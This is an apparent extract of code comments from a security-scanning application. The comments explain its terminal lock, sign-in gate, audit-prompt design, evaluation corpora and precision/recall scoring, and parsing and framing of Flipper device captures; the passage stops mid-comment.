 *    fallback for an install that sets nothing.
 *
 *  ARMED FOR THE SESSION
 *    Once the passphrase is accepted it stays armed until the tab closes
 *    (sessionStorage), so an operator is not re-prompted every time they open
 *    the console during one sitting. Closing the tab drops it.
 *
 *  EDIT THIS FILE WHEN
 *    - the operator changes the passphrase, or the lock graduates to a real
 *      server-checked challenge.
 */
```

**Line 42** 

```
/** Fallback when the server sends no TERMINAL_PASSPHRASE. See the header. */
```

**Line 57** 

```
/** False when the server has CLI disabled or nobody is signed in. */
```

**Line 59** 

```
/** From /api/runtime (operator-only); falls back to the default constant. */
```

**Line 61** 

```
/**
   * The server has the interactive shell (8.5) on: once unlocked, show a real
   * PTY terminal instead of the allowlisted scanner runner.
   */
```

**Line 79** 

```
// Escape closes the overlay. Registered unconditionally (hooks rules); the
```

**Line 80** 

```
// listener no-ops while closed.
```

**Line 98** 

```
// sessionStorage can throw in private mode; arm for this render anyway.
```

**Line 110** 

```
/* title bar */
```

**Line 126** 

```
/* body */
```

**Line 169** 

```
// A real PTY (8.5). The container needs a definite height for xterm
```

**Line 170** 

```
// to measure rows against, hence the explicit calc.
```

## src/client/08-components/UrlScanPanel.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.4  URL SCAN PANEL - fetch a page, then decide what to audit
 * ===========================================================================
 *
 *  THE TWO-STEP FLOW IS THE POINT
 *    Fetch first, audit second, with a box in between for pasting BACKEND
 *    source. A page's HTML and JavaScript only show the client half of an
 *    application, and most interesting findings live on the server side.
 *    Auditing immediately would throw that opportunity away.
 *
 *  "Read-only - like View Source" IS LOAD-BEARING COPY
 *    A tool that fetches a URL you typed should say plainly that it only
 *    reads. Users are right to wonder, and an unanswered question about what a
 *    security tool does to a target is a bad thing to leave lying around.
 */
```

## src/client/09-brand/KanaimaMark.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C9.1  THE MARK - a black jaguar in a shield
 * ===========================================================================
 *
 *  WHAT IT IS
 *    Sentinel is the platform. Kanaima is the intelligence inside it - named
 *    for the shape-shifting hunter of Guyanese Amerindian tradition, which
 *    takes the form of a jaguar.
 *
 *  THE ONE IDEA IN THE DRAWING
 *    The head is not drawn. It EMERGES. Light falls from above, the brow
 *    catches it, the jaw falls away to pure black, and there is no outline
 *    anywhere. The eyes are the only real light source.
 *
 *    Three earlier versions got this wrong and each was rendered and looked
 *    at before being thrown away:
 *      1. A rim-lit outline read as a DRAWING of a cat, not a cat in a dark
 *         room - the edge was doing work the darkness should do.
 *      2. A broad radial glow read as fog: a soft blob with no form in it,
 *         because a radial glow has no direction and a head is only legible
 *         when light has one.
 *      3. A directional falloff over a tighter radial is what works.
 *
 *  WHY EVERY GRADIENT ID IS SUFFIXED
 *    SVG ids are GLOBAL to the document, not scoped to their svg element. Two
 *    marks on one page sharing an id means the second silently steals the
 *    first's gradient, and the bug looks like a rendering glitch rather than
 *    a naming collision. The size makes each instance's ids unique.
 *
 *  EDIT THIS FILE WHEN
 *    - the mark changes (it is drawn once, here, and used everywhere)
 */
```

**Line 37** 

```
/** Shield border weight. Thicker at small sizes or it vanishes. */
```

**Line 43** 

```
// Hairlines disappear as the mark shrinks, so the ring gets heavier.
```

**Line 113** 

```
/**
 * The skull.
 *
 * Broader than it is tall, with small ROUNDED ears set wide and low. Two
 * earlier drafts had tall pointed ears and a narrow face, and both read as a
 * house cat - with no interior detail, the proportions ARE the species.
 */
```

**Line 126** 

```
/** The mark plus the name, as used in the header and on the sign-in screen. */
```

## src/components/AuthGate.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  AUTH GATE - the sign-in screen
 * ===========================================================================
 *
 *  WHAT CHANGED, AND WHY THE SIGN-UP TAB IS GONE
 *    This used to offer "Don't have access? Sign up", backed by
 *    supabase.auth.signUp, which was open to the internet by default.
 *    Combined with the code treating any valid session as full operator
 *    access, that was a complete remote code execution path reachable by a
 *    stranger clicking a link on this very screen.
 *
 *    Removing the tab is not cosmetic. Accounts are created by an operator
 *    with shell access to the host:
 *
 *        npm run analyst -- --create you@example.com --duty operator
 *
 *    Whoever runs that already has the machine, so there is nothing left to
 *    escalate to.
 *
 *  NO TOKEN IS HANDLED HERE
 *    signIn() returns an identity, not a credential. The session arrives as
 *    an HttpOnly cookie the browser stores and this code cannot read. See
 *    src/lib/auth-client.ts.
 */
```

**Line 35** 

```
/** Provided only when the app is usable without signing in. */
```

**Line 45** 

```
// This screen renders before anybody is signed in, so it asks the server
```

**Line 46** 

```
// for its own configuration rather than being handed one. /api/runtime
```

**Line 47** 

```
// serves the site key to anonymous callers by design (7.5), and returns
```

**Line 48** 

```
// captcha: null on the installs - most of them - that have none.
```

**Line 58** 

```
// A fresh token per attempt. They are single use, so reusing one across
```

**Line 59** 

```
// a mistyped password and the retry would fail the second attempt for
```

**Line 60** 

```
// the wrong reason entirely.
```

**Line 65** 

```
// The server returns ONE message for a wrong password and a missing
```

**Line 66** 

```
// account, so this cannot accidentally reveal which it was.
```

**Line 128** 

```
/*
              The challenge draws itself here, and on most attempts draws
              nothing: it is configured interaction-only, so a visitor
              Cloudflare is already confident about sees no puzzle at all. The
              container is rendered only when the server asked for one.
            */
```

## src/constants.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  THE AUDIT INSTRUCTION - what Kanaima is asked to do
 * ===========================================================================
 *
 *  This file is the detection engine. Everything else in the repository
 *  transports, governs, stores and displays what these words produce, so a
 *  sentence added here is a change to the product, not to a string.
 *
 *  WHAT CHANGED IN PHASE 5, AND WHY EACH ONE WAS A DEFECT
 *
 *  1. ASKING FOR THINGS THE INPUT CANNOT CONTAIN
 *       The old category 3 asked for "impossible travel", "off-hours
 *       access", "CPU/memory spikes" and "zombie resources" - from a source
 *       file. None of those are knowable from static text; they are
 *       questions about telemetry that is not in the payload.
 *
 *       A model asked to find something that is not there does not answer
 *       "not applicable". It produces the most plausible thing it can, which
 *       is an invented finding. Every impossible category is a standing
 *       false-positive generator, so they are gone. What survived from that
 *       category is the part that IS visible in code: cleartext protocols.
 *
 *  2. FORBIDDING THE STANDARD TAXONOMY
 *       The old instruction said: do not mention OWASP, CWE-adjacent
 *       frameworks, NIST or CIS, and use opaque labels like "Cryptography
 *       2.3". Those section numbers refer to nothing. They cannot be looked
 *       up, cannot be compared against another scanner, and cannot be
 *       measured against a labelled corpus - which makes the evaluation in
 *       Phase 5e impossible by construction.
 *
 *       It also contradicted the schema: migration 100 documents at length
 *       that "weakness" was chosen because CWE is the standard catalogue
 *       this kind of finding is classified against. The database named the
 *       taxonomy and the prompt banned it.
 *
 *       CWE is a public catalogue maintained by MITRE, not a certification
 *       and not a vendor. Citing CWE-89 for SQL injection is how findings
 *       become checkable by somebody other than their author.
 *
 *  3. NO INSTRUCTION TO ABSTAIN
 *       Nothing told the model it was allowed to find nothing. Combined with
 *       a long category list, that is pressure to produce output, and the
 *       output of a model under pressure to find something is a finding.
 *       The precision rules below are the counterweight.
 *
 *  4. NO LINE NUMBERS
 *       Findings could not be placed in the file, so they cannot be rendered
 *       as annotations on a diff. Requested now.
 */
```

**Line 148** 

```
// Added in Phase 5. Deliberately NOT in `required` below, even
```

**Line 149** 

```
// though the instruction asks for all three.
```

**Line 150** 

```
//
```

**Line 151** 

```
//   A required property that the model omits fails schema
```

**Line 152** 

```
//   validation, and the whole audit is lost - every good finding
```

**Line 153** 

```
//   in it discarded because one lacked a line number. The
```

**Line 154** 

```
//   instruction asks; the schema tolerates. A finding that arrives
```

**Line 155** 

```
//   without a CWE is still a finding worth showing.
```

## src/eval/corpus.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  EVAL 1  THE CORPUS - loading the ground truth
 * ===========================================================================
 *
 *  WHY THE CREDENTIALS ARE NOT IN THE FILES
 *    The corpus needs files that contain real-shaped credentials, because a
 *    detector that only works on made-up shapes is not a detector. But a
 *    repository must not contain anything shaped like a credential:
 *
 *      - GitHub push protection rejects the commit, correctly. It already
 *        did once, on the Slack and Stripe fixtures in secret.test.ts.
 *      - The override link GitHub offers is one click whether the string is
 *        fake or real, and taking it is the habit that eventually lets a
 *        real key through.
 *      - Anyone else's scanner pointed at this repository would light up on
 *        it, which is an unkind thing to do to a security tool's users.
 *
 *    So the corpus files hold PLACEHOLDERS, and this module substitutes the
 *    real shapes at load time. What reaches the detector is byte-identical
 *    to a file with a committed key in it. What is stored in git contains no
 *    credential at all.
 *
 *    Substitution preserves line numbers exactly - a placeholder is replaced
 *    in place, on its own line - so the labels stay correct.
 */
```

**Line 35** 

```
/**
 * Structurally valid, never issued to anyone.
 *
 * Assembled from parts for the same reason as the fixtures in
 * secret.test.ts: no literal credential exists in any source file, including
 * this one.
 */
```

**Line 46** 

```
// NOT a run of X's. The first version of this fixture used
```

**Line 47** 

```
// .../XXXXXXXXXXXXXXXXXXXXXXXX, and the evaluation scored it a MISS -
```

**Line 48** 

```
// correctly, because the scanner's placeholder rule suppresses runs of X
```

**Line 49** 

```
// and a real webhook token is random. An unrealistic fixture measures the
```

**Line 50** 

```
// fixture rather than the detector.
```

**Line 57** 

```
// ---------------------------------------------------------------------
```

**Line 58** 

```
// Added in phase 9, when the corpus grew from 25 cases to 100.
```

**Line 59** 

```
//
```

**Line 60** 

```
// ONE ISSUER PER PLACEHOLDER, DELIBERATELY.
```

**Line 61** 

```
//   The scanner has a rule per issuer, and a corpus that exercised only
```

**Line 62** 

```
//   AWS and Stripe would report a precision earned by two rules and
```

**Line 63** 

```
//   claimed by twenty. Every issuer with a rule now has at least one case,
```

**Line 64** 

```
//   so the number covers what it says it covers.
```

**Line 65** 

```
// ---------------------------------------------------------------------
```

**Line 68** 

```
// GITHUB PUSH PROTECTION REJECTED THIS ONE AS A LITERAL, AND WAS RIGHT TO.
```

**Line 69** 

```
//   A Twilio Account SID is not itself a secret - it is the AUTH_TOKEN
```

**Line 70** 

```
//   beside it that this case measures - but it is structurally
```

**Line 71** 

```
//   recognisable, and a repository that trips anybody else's scanner is an
```

**Line 72** 

```
//   unkind thing to hand a security tool's users. The override link
```

**Line 73** 

```
//   GitHub offers looks the same whether the string is real or invented,
```

**Line 74** 

```
//   so it stays unclicked and the fixture gets assembled instead.
```

**Line 97** 

```
// PRIVATE KEY HEADERS.
```

**Line 98** 

```
//   Only the armour line matters to the detector, and only the armour line
```

**Line 99** 

```
//   is here. A corpus file holding a complete key body, even a discarded
```

**Line 100** 

```
//   one, is a corpus file somebody will eventually try to use.
```

**Line 118** 

```
/** True when the file is expected to produce nothing at all. */
```

**Line 136** 

```
// A corpus file with no entry in labels.json would be scored as clean by
```

**Line 137** 

```
// accident, which silently inflates the false-positive count on a file
```

**Line 138** 

```
// nobody meant to be clean. Refuse instead.
```

**Line 147** 

```
// And the reverse: a label naming a file that does not exist means a case
```

**Line 148** 

```
// silently stopped being measured.
```

## src/eval/corroboration-lift.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  EVAL 5  CORROBORATION LIFT - does agreement actually predict truth?
 * ===========================================================================
 *
 *  THE QUESTION THIS ANSWERS, AND WHY IT GATES A FEATURE
 *    Phase 11 Step 1 built the mechanism: corroborate() finds findings that two
 *    independent detectors agree on, and exposureOf() carries a bounded
 *    multiplier (x1.25 same-input, x1.5 different-input). Step 2, from
 *    docs/CORROBORATION.md sec 6, is the measurement that decides whether that
 *    multiplier ships at all:
 *
 *      Are corroborated findings actually more often REAL than uncorroborated
 *      ones? If not, the multiplier belongs at 1.0 and the feature does not
 *      ship.
 *
 *    Writing that rule down is what stops corroboration becoming a feature that
 *    exists because it sounded clever. This file is the instrument; the verdict
 *    is whatever it measures, not what we hoped.
 *
 *  HOW IT MEASURES
 *    Over the labelled corpus, every reported finding is either REAL (it matched
 *    a ground-truth label, judge()'s `matched`) or a FALSE POSITIVE. Each
 *    finding is also either uncorroborated or corroborated at a tier
 *    (corroborate()). Bucket the findings, and the fraction real in each bucket
 *    is P(real | bucket), with a Wilson lower bound because the buckets are
 *    small.
 *
 *  THE SHIP RULE, STATED BEFORE THE NUMBERS
 *    A tier's multiplier is justified only when that tier's corroborated
 *    findings are measurably more reliable than the uncorroborated baseline -
 *    the corroborated rate's Wilson LOWER bound must clear the uncorroborated
 *    POINT rate. Anything less is not evidence, it is noise dressed as a lift,
 *    and the honest response is a multiplier of 1.0. Too few corroborated
 *    findings to tell (the likely outcome on a small corpus without a model
 *    run) is its own answer: "not yet", not "ship it".
 *
 *  IT NEEDS A CROSS-DETECTOR DATASET
 *    Corroboration is agreement BETWEEN detectors, so a deterministic-only run
 *    (secret + dependency + host) rarely produces any: those detectors seldom
 *    name the same coordinate. The measurement earns its number on a run that
 *    includes the model, whose line-level findings overlap the deterministic
 *    ones. On a dataset with no corroborated findings this reports exactly that,
 *    which is honest, not a failure.
 *
 *  EDIT THIS FILE WHEN
 *    - the ship rule changes (say it here first, then change the code), or a new
 *      corroboration tier is added.
 */
```

**Line 54** 

```
/** One case's findings, and which of them are real (matched a label). */
```

**Line 57** 

```
/** Identity test: true when this finding matched a ground-truth label. */
```

**Line 65** 

```
/** real / total, or 0 when the bucket is empty. */
```

**Line 67** 

```
/** Wilson lower bound of the rate - the honest floor given the sample size. */
```

**Line 73** 

```
/** The lower bound of the corroborated rate minus the baseline point rate. */
```

**Line 80** 

```
// uncorroborated
```

**Line 81** 

```
// same-input, different-input
```

**Line 83** 

```
/** True only when at least one tier's multiplier is measurably justified. */
```

**Line 87** 

```
/**
 * Below this many corroborated findings in a tier, no honest verdict is
 * possible - the interval is too wide to separate signal from noise, so the
 * answer is "not measured yet", never "ship it".
 */
```

**Line 104** 

```
/**
 * Measure the lift across a judged corpus. Pure: hand it the findings and a
 * realness test per case, get back the buckets and the per-tier verdict.
 */
```

## src/eval/detect-corpus.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  EVAL 4  DETECTION CORPUS - measuring the SIEM rules against a benchmark
 * ===========================================================================
 *
 *  WHAT THIS IS FOR
 *    The detection rules (server 3.26) are TESTED for firing correctly on
 *    crafted input, which is correctness, not accuracy. RESUME(detect-evidence)
 *    reserved the accuracy work: a rule has a precision and a recall like any
 *    detector, and neither had been measured against a labelled event corpus.
 *    This is that corpus and its scorer, the same shape as the host corpus
 *    (EVAL 3).
 *
 *  THE HONESTY PROBLEM, AND HOW IT IS AVOIDED
 *    A mechanical detector is easy to fake a score for: whoever writes the
 *    cases can decide the answers. So the answer key is grounded in an EXTERNAL
 *    catalogue - each expected detection cites the MITRE ATT&CK technique the
 *    rule claims (the `attack` field), the same way the host corpus cites CIS.
 *
 *    The other half of the honesty is the CLEAN cases. Firing on five failures
 *    is easy; staying silent on four, on five spread beyond the window, and on
 *    two addresses that each stay under the threshold is what separates a
 *    detector from a tripwire. Those cases carry as much weight as the hits,
 *    the same way the empty arrays do in eval/labels.json.
 *
 *  IT FEEDS THE REAL CORRELATION, NOT A PRE-JUDGED SHAPE
 *    A case stores raw material - bursts of events for a source, spaced in time
 *    - and the loader expands them into the SAME EventRow the database edge
 *    produces, then runs the SAME runDetections. So the score covers the
 *    grouping, the sliding window, and the thresholds together, not a shape
 *    somebody already decided the answer to.
 *
 *  WHAT A SMALL CORPUS MEANS FOR THE NUMBER
 *    The corpus is small, so the Wilson lower bound is modest even at 100%
 *    precision. That is the correct, honest outcome, not a disappointment - the
 *    same property the host corpus has. Grow eval/detect-corpus.json to tighten
 *    it.
 *
 *  EDIT THIS FILE WHEN
 *    - the corpus grows (add cases to eval/detect-corpus.json), or the
 *      EventRow shape or a rule's contract changes.
 */
```

**Line 52** 

```
/** A fixed base time; burst offsets are added to it so cases are reproducible. */
```

**Line 55** 

```
/** One expected detection, anchored to the technique the rule claims. */
```

**Line 58** 

```
/** The grouped value the detection must carry (an IP, or the actor). */
```

**Line 60** 

```
/** The MITRE ATT&CK technique this answer is grounded in, e.g. "T1110". */
```

**Line 65** 

```
/** A run of like events for one source, expanded by the loader into EventRows. */
```

**Line 79** 

```
/** A case as written in eval/detect-corpus.json - raw material, not events. */
```

**Line 92** 

```
/** True when the case must produce nothing: any detection is a false positive. */
```

**Line 96** 

```
/** Expand one case's bursts into the EventRows runDetections consumes. */
```

**Line 145** 

```
/**
 * Score one case. A label is matched by an unclaimed detection of the same rule
 * carrying the same entity. One label, one match - a rule that fires twice for
 * one expected detection is one true positive and one false positive, the same
 * rule metrics.ts uses for the source corpus.
 */
```

**Line 181** 

```
/** Wilson lower bound of precision - the honest floor for the rule set. */
```

**Line 187** 

```
/** Run the whole detection corpus through the real rules and score it. */
```

## src/eval/host-corpus.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  EVAL 3  HOST CORPUS - measuring the host detector against a benchmark
 * ===========================================================================
 *
 *  WHAT THIS IS FOR
 *    The host detector (3.17, 3.19) enters the ranking at the unmeasured
 *    placeholder (Wilson lower bound 0.207), exactly like a detector nobody
 *    has scored. This is the corpus that scores it, so DETECTOR_EVIDENCE.host
 *    can hold a measured number instead of a guess. RESUME(host-evidence)
 *    reserved this work; this is it.
 *
 *  THE HONESTY PROBLEM, AND HOW IT IS AVOIDED
 *    A mechanical detector is easy to fake a score for: if the same person
 *    writes both the test cases AND the "correct" answers, precision is
 *    whatever they decide it is. So the answer key here is NOT an opinion - it
 *    cites the CIS Benchmark for Linux (the `cis` field on every label). Each
 *    expected finding points at a numbered, published hardening rule, and each
 *    clean case is clean because no CIS rule is violated. The grader is an
 *    external standard, not this file's author.
 *
 *    The other half of the honesty is the CLEAN cases. Flagging root login is
 *    easy; staying quiet about a per-user Match block, a loopback-only
 *    service, or SSH simply answering on port 22 is what separates a detector
 *    from a tripwire. Those cases are the more valuable half, the same way the
 *    empty arrays are in eval/labels.json.
 *
 *  IT FEEDS REAL FACTS, NOT PRE-JUDGED ONES
 *    A case stores raw material - the text of sshd_config, the lines `ss`
 *    prints, octal file modes - and the loader builds a HostFacts the way the
 *    machine would, running the SAME parseSockets the live probe uses. So the
 *    score covers the socket parsing and the posture judgement together, not
 *    just a shape somebody already decided the answer to.
 *
 *  WHAT IT DOES NOT COVER, STATED PLAINLY
 *    statMode's actual filesystem read is not exercised (a fixture cannot own
 *    a real /etc/shadow), so file MODES are supplied and the group/other bit
 *    is computed here by the same rule facts.ts uses. And the corpus is
 *    small, so the Wilson lower bound will be modest even at 100% precision -
 *    which is the correct, honest outcome, not a disappointment.
 *
 *  EDIT THIS FILE WHEN
 *    - the host corpus grows (add cases to eval/host-corpus.json), or the
 *      HostFacts shape changes.
 */
```

**Line 57** 

```
/** One expected finding, anchored to a published benchmark rule. */
```

**Line 60** 

```
/** A substring that must appear in the finding's affectedCode to match it. */
```

**Line 62** 

```
/** The external rule this answer is grounded in, e.g. "CIS 5.2.7". */
```

**Line 67** 

```
/** A case as written in eval/host-corpus.json - raw material, not a HostFacts. */
```

**Line 73** 

```
/** Raw `ss -tulpn` output; parsed by the real parseSockets. */
```

**Line 86** 

```
/** True when the case must produce nothing: any finding is a false positive. */
```

**Line 95** 

```
/** The same rule facts.ts (statMode) uses: any group or other bit set. */
```

**Line 100** 

```
/** Turn a written-down case into the HostFacts the detector consumes. */
```

**Line 106** 

```
// posture.ts does not read ownedByThisUser, so a fixed value is honest.
```

**Line 157** 

```
/**
 * Score one case. A label is matched by an unclaimed finding of the same CWE
 * whose affectedCode contains the label's `match` string. One label, one
 * match - reporting the same problem twice is one true positive and one false
 * positive, the same rule metrics.ts uses for the source corpus.
 */
```

**Line 196** 

```
/** Wilson lower bound of precision - the number DETECTOR_EVIDENCE.host holds. */
```

**Line 198** 

```
/** {correct, reported} to paste into DETECTOR_EVIDENCE.host. */
```

**Line 203** 

```
/** Run the whole host corpus through the real detector and score it. */
```

## src/eval/metrics.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  EVAL 2  METRICS - what "accurate" is allowed to mean
 * ===========================================================================
 *
 *  THE THREE NUMBERS, IN PLAIN WORDS
 *
 *    PRECISION   of everything the tool reported, how much was real.
 *                Low precision means noise. Developers mute a noisy scanner,
 *                and a muted scanner has an effective recall of zero
 *                regardless of what it can detect in a lab.
 *
 *    RECALL      of everything that was really there, how much it found.
 *                Low recall means false confidence, which is the worse
 *                failure for a security tool: a clean report on vulnerable
 *                code is not a neutral outcome, it is a reassuring one.
 *
 *    F1          the harmonic mean of the two. Harmonic, not arithmetic, so
 *                a tool cannot score well by being excellent at one and
 *                useless at the other. Report 500 findings on every file and
 *                recall is perfect; report nothing ever and precision is
 *                undefined. F1 refuses both.
 *
 *  THE MATCHING RULE, WHICH IS THE PART THAT CAN BE ARGUED WITH
 *    A finding counts as having found a labelled weakness when:
 *
 *      1. the CWE identifiers are equal, and
 *      2. the reported line is within LINE_TOLERANCE of the labelled line
 *
 *    Both halves matter. Without the CWE, a tool that reported "something is
 *    wrong here" on the right line would score as a hit, which rewards vague
 *    output. Without the line, a tool that reported a SQL injection anywhere
 *    in a file containing one would score as a hit, which rewards guessing
 *    the file's theme rather than locating the flaw.
 *
 *    The tolerance exists because a reviewer can reasonably place a finding
 *    on the assignment or on the statement that uses it, and both are the
 *    same finding. Three lines is generous enough to allow that and tight
 *    enough that a finding elsewhere in the file does not count.
 *
 *    A finding with NO line number is matched on CWE alone, and this is
 *    recorded as an imprecise match rather than silently treated as equal to
 *    a located one.
 *
 *  ONE LABEL, ONE MATCH
 *    A label can be claimed once. Reporting the same SQL injection four
 *    times is one true positive and three false positives, not four true
 *    positives - otherwise repeating yourself would be a scoring strategy.
 */
```

**Line 60** 

```
/** What went wrong, for the report. Empty on a perfect case. */
```

**Line 63** 

```
/**
   * The findings that DID match a label.
   *
   * The count alone was enough for a score, and throwing the findings away
   * meant the positive class of a labelled dataset was discarded on every
   * run. A paid evaluation judges every finding as real or not; that is
   * exactly the training data a per-finding model needs (L.7), and it was
   * being computed and dropped.
   */
```

**Line 82** 

```
/** Clean cases that produced nothing, over clean cases total. */
```

**Line 93** 

```
// No line reported: fall back to CWE alone rather than scoring it a miss.
```

**Line 94** 

```
// Refusing to match would punish a detector for being vague in a way the
```

**Line 95** 

```
// precision number already punishes it for.
```

**Line 100** 

```
/**
 * Score one file.
 *
 * Greedy nearest-line assignment. A label takes the closest unclaimed
 * finding that matches its CWE, so when a tool reports the same weakness
 * twice the better-located report is the one that counts and the other
 * becomes a false positive.
 */
```

**Line 148** 

```
/** Combine per-file judgements into the headline numbers. */
```

**Line 157** 

```
// Zero denominators are reported as 0, not as NaN or as 1.
```

**Line 158** 

```
//
```

**Line 159** 

```
//   A tool that reported nothing at all has tp+fp = 0. Calling that
```

**Line 160** 

```
//   precision 1.0 - technically defensible, "nothing it said was wrong" -
```

**Line 161** 

```
//   would let a detector that does nothing score perfectly, which is the
```

**Line 162** 

```
//   single most misleading number this file could produce.
```

**Line 168** 

```
// A case is found by name, so two cases sharing one would both resolve to
```

**Line 169** 

```
// the same judgement and be counted alike. In the real corpus names are
```

**Line 170** 

```
// filenames and cannot collide, which is exactly why this would never be
```

**Line 171** 

```
// noticed - it would silently report a file as quiet because a different
```

**Line 172** 

```
// file of the same name was.
```

**Line 173** 

```
//
```

**Line 174** 

```
// A test with two cases both called "t" found it. Refusing is better than
```

**Line 175** 

```
// guessing: a scorekeeper that returns a plausible wrong number is worse
```

**Line 176** 

```
// than one that stops.
```

## src/flipper/captures.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  FLIPPER F.6  CAPTURES - read a Flipper file as what it actually is
 * ===========================================================================
 *
 *  WHAT THIS IS
 *    A Flipper's saved files are plain-text key/value records: an .nfc holds a
 *    card's UID and type, a .sub a Sub-GHz frequency and protocol, an .ir a
 *    remote's codes. This recognises the format, pulls the fields worth showing,
 *    and builds the text handed to the audit - so the model is told it is looking
 *    at an NFC clone or a replayable RF capture, not just a blob. Pure logic,
 *    unit tested.
 *
 *  WHY THE AUDIT GETS A PREAMBLE, NOT THE RAW FILE
 *    The auditor's instinct on a bare key/value dump is "this is config". Naming
 *    the artifact and asking the security question (cloneable? replayable? a
 *    static identifier?) is the difference between a shrug and a useful finding.
 *
 *  EDIT THIS FILE WHEN
 *    - a new Flipper file type should be recognised, or a type's key fields change.
 */
```

**Line 28** 

```
/** Human name for the artifact, e.g. "NFC card". */
```

**Line 30** 

```
/** The fields worth surfacing, in display order. */
```

**Line 34** 

```
/** File extension to a human artifact name. Anything else is not a known capture. */
```

**Line 44** 

```
/** The key fields to surface per type, in the order they should read. */
```

**Line 59** 

```
/**
 * The device app that opens a capture for emulation/replay, keyed by extension.
 * These are the firmware's registered app ids; they can drift between firmware
 * builds, so a start that the device refuses is reported, not hidden. null means
 * there is no app to open this kind of file with.
 */
```

**Line 74** 

```
/** Which device app emulates this file, or null when none applies. */
```

**Line 79** 

```
/** First occurrence of each "Key: value" line, trimmed. Later dupes are ignored. */
```

**Line 94** 

```
/**
 * Recognise a Flipper capture and pull its key fields, or null when the file is
 * not a known type (the panel then just shows the text).
 */
```

**Line 111** 

```
/**
 * Build the text sent to the audit: name the artifact, ask the security
 * question, then include the raw file. For an unknown type it still frames it
 * as a Flipper file so the model has the right context.
 */
```

## src/flipper/flipper-proto.d.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * Types for the generated static module flipper-proto.js (F.4).
 *
 * The generated file is 25k lines of machine output with no useful types of its
 * own; this hand-written declaration exposes only what buildCodec touches - the
 * PB.Main message type - as a protobufjs Type, which already carries
 * encode/decode/verify/create/toObject. Regenerate the .js with
 * `npm run proto:gen`; this file rarely needs to change.
 */
```

## src/flipper/framing.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  FLIPPER F.1  FRAMING - turning a byte stream into whole protobuf messages
 * ===========================================================================
 *
 *  WHAT THIS IS, AND WHAT IT IS NOT
 *    This is the ONE piece of the Flipper V0.5 spike that is pure logic and can
 *    be tested without the device: the length-prefix framing that sits under
 *    the RPC. It is deliberately transport-agnostic - USB (Web Serial) and BLE
 *    (Web Bluetooth) both hand it the same thing, a sequence of byte chunks
 *    that do NOT respect message boundaries - and it emits whole messages.
 *
 *    It knows nothing about protobuf CONTENT. Decoding a PB_Main into
 *    system.info is the generated code's job (Task 2, from the .proto files).
 *    This layer only answers "where does one message end and the next begin",
 *    which is the question a stream of bytes cannot answer for itself.
 *
 *  THE WIRE FORMAT
 *    Flipper's serial RPC frames each PB_Main with protobuf's own length-
 *    delimited encoding: a base-128 varint giving the message length, then
 *    exactly that many bytes. It is the same shape as protobuf's
 *    writeDelimitedTo / parseDelimitedFrom, so the generated code and this
 *    framing agree without a custom envelope.
 *
 *  WHY A READER WITH STATE, NOT A PARSE FUNCTION
 *    A chunk can split a message anywhere - mid-varint, mid-body - and two
 *    messages can arrive in one chunk. So the reader HOLDS the leftover bytes
 *    between pushes and emits only complete frames. Byte-at-a-time input must
 *    produce the identical result as one big chunk; the test feeds both.
 *
 *  FAIL CLOSED ON A BAD LENGTH
 *    A corrupt or malicious length prefix could name a message larger than any
 *    real Flipper frame, which would make the reader buffer for ever waiting
 *    for bytes that never come. MAX_FRAME_BYTES caps it: a length past the cap
 *    is a protocol error, not a reason to grow memory without bound. The spike
 *    guard-rail discipline (fail closed) starts here, not at the UI.
 *
 *  EDIT THIS FILE WHEN
 *    - the transport changes the delimiting (it should not; this is protobuf's
 *      own framing), or the frame-size cap needs tuning to a measured maximum.
 */
```

**Line 43** 

```
/**
 * The largest frame we will assemble. Flipper RPC messages are small - a
 * system.info response is well under a kilobyte, a capture a few kilobytes - so
 * 1 MiB is far above anything real and still refuses a runaway length. Chosen
 * high enough to never reject a legitimate frame, low enough to bound memory.
 */
```

**Line 51** 

```
/** A decoded varint, or null when the buffer does not yet hold a whole one. */
```

**Line 54** 

```
/** How many bytes the varint occupied. */
```

**Line 58** 

```
/**
 * Read a base-128 varint from the front of `buf`. Returns null when the varint
 * is incomplete (the continuation bit is set on the last byte available), which
 * is the signal to wait for more bytes rather than to fail.
 */
```

**Line 71** 

```
// A varint longer than 5 bytes cannot be a uint32 length - refuse it rather
```

**Line 72** 

```
// than shift into nonsense. Real frame lengths fit in five bytes.
```

**Line 75** 

```
// continuation bit still set: incomplete, wait for more
```

**Line 78** 

```
/** Encode a non-negative integer as a base-128 varint. */
```

**Line 93** 

```
/** Prefix a message with its varint length, ready to write to the transport. */
```

**Line 109** 

```
/**
 * Reassembles whole messages from a byte stream that arrives in arbitrary
 * chunks. Hand it whatever the transport read; take back zero or more complete
 * message bodies (the length prefix stripped).
 */
```

**Line 117** 

```
/**
   * Add a chunk and return every complete message it completed. A chunk that
   * finishes no message returns []; a chunk carrying three returns three.
   */
```

**Line 127** 

```
// not even a full length prefix yet
```

**Line 135** 

```
// body not fully here yet
```

**Line 144** 

```
/** Bytes held back waiting for the rest of a message. Zero between frames. */
```

**Line 149** 

```
/** Drop any buffered partial frame, e.g. after a transport reset. */
```

**Line 155** 

```
/**
 * How many bytes of not-yet-validated stream to keep while hunting for the
 * first real frame. A Flipper RPC message is well under a kilobyte, so a few KB
 * is a window that never discards the START of a genuine frame yet bounds the
 * memory a flood of garbage can hold. See SyncingFrameReader.
 */
```

**Line 163** 

```
/**
 * A FrameReader that assumes NOTHING about where the stream begins.
 *
 *  WHY THIS EXISTS - THE CLI-TO-RPC TRANSITION
 *    When the Flipper's serial port opens it is in CLI mode and emits ASCII -
 *    the echoed `start_rpc_session`, a prompt, a banner - before it switches to
 *    binary RPC. Those bytes are not frames, but the plain FrameReader trusts
 *    the first byte as a varint length and mis-parses them, which is exactly the
